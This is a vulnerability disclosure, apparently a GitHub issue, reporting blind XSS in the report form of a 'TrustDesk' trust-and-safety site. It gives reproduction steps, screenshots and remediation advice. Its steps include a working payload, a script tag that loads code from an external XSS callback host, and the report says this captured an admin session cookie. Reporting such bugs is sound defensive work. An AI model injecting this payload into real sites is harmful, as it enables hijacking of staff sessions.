## Title
Blind XSS - TrustDesk Safety & Trust Center
<!-- Write a short, clear title describing the vulnerability and where it was found. Example: Stored XSS in User Profile -->

## Description
**Affected URL:** https://trustdesk.pwnedbox.site/
<!-- Explain what the vulnerability is, where it exists, and why it is a security issue. Include the affected URL or endpoint. -->
A blind cross-site scripting (XSS) vulnerability exists in the trust and safety report submission flow. A submitted payload executes when the report is displayed in the admin review queue and sends a callback to an XSS reporting service.
## Steps to Reproduce
<!-- Provide clear, numbered steps so another person can reproduce the issue. Include required requests, parameters, and actions. -->
1. Visit https://trustdesk.pwnedbox.site/ and click **Make a report**.
2. Enter the following payload in the **Report title**, **Reported URL**, **What happened?**, and **Evidence & context** fields:

   ```html
   '"><script src=https://xss.report/c/satyabratabehera60165></script>
   ```

3. Select a report type and severity, then click **Submit report**.
4. Sign in to the admin dashboard and view the review queue.
5. Check the XSS reporting dashboard for a callback from the admin page.
## POC (Proof of Concept)
<!-- Add screenshots, HTTP requests/responses, payloads, or videos that demonstrate the vulnerability. -->
1. TrustDesk homepage with the **Make a report** button.

<img width="1920" height="968" alt="1" src="https://github.com/user-attachments/assets/2487fc62-d3c8-4e88-b753-9e3fe94ff553" />

2. Report form containing the payload in multiple fields.

<img width="1920" height="964" alt="2" src="https://github.com/user-attachments/assets/1e37d8d3-1941-4822-93e7-873dc8bfd9a6" />

3. Confirmation that the report was added to the review queue.

<img width="1920" height="965" alt="3" src="https://github.com/user-attachments/assets/97ea5fec-9e50-42c9-bca8-11997b0210e0" />

4. Case tracking page displaying the submitted report.

<img width="1920" height="968" alt="4" src="https://github.com/user-attachments/assets/deb47411-da73-40f3-9ec2-83b0525d7fa5" />

5. Staff sign-in page.

<img width="1920" height="972" alt="5" src="https://github.com/user-attachments/assets/3247dccc-dc62-471c-9dad-e0f68c1cfdae" />

6. Submitted report displayed in the admin review queue.

<img width="1920" height="965" alt="6" src="https://github.com/user-attachments/assets/8e26fc0a-4f21-42af-81d6-cba91bdc3387" />

7. XSS reporting dashboard showing a callback from the admin page.

<img width="1920" height="967" alt="7" src="https://github.com/user-attachments/assets/fff93700-9987-4438-ada5-32a68d9c73dc" />

8. Callback details showing the affected URL and captured session cookie.

<img width="1920" height="970" alt="8" src="https://github.com/user-attachments/assets/ea2e9dd3-fd24-4188-9fd4-8c0f694cf775" />

## Impact
<!-- Explain what an attacker could achieve, who could be affected, and the realistic security consequences. -->
An attacker can submit a report containing JavaScript that executes in a staff member’s browser. The script can access JavaScript-readable cookies, including the captured session cookie.
## Remediation
<!-- Suggest specific steps to fix the vulnerability. Include secure coding practices or configuration changes where appropriate. -->
1. Apply context-aware output encoding to report fields displayed in the admin panel.
2. Render user-supplied content as text rather than HTML.
3. Set session cookies with the `HttpOnly`, `Secure`, and appropriate `SameSite` attributes.
4. Implement a restrictive Content Security Policy as an additional layer of protection.
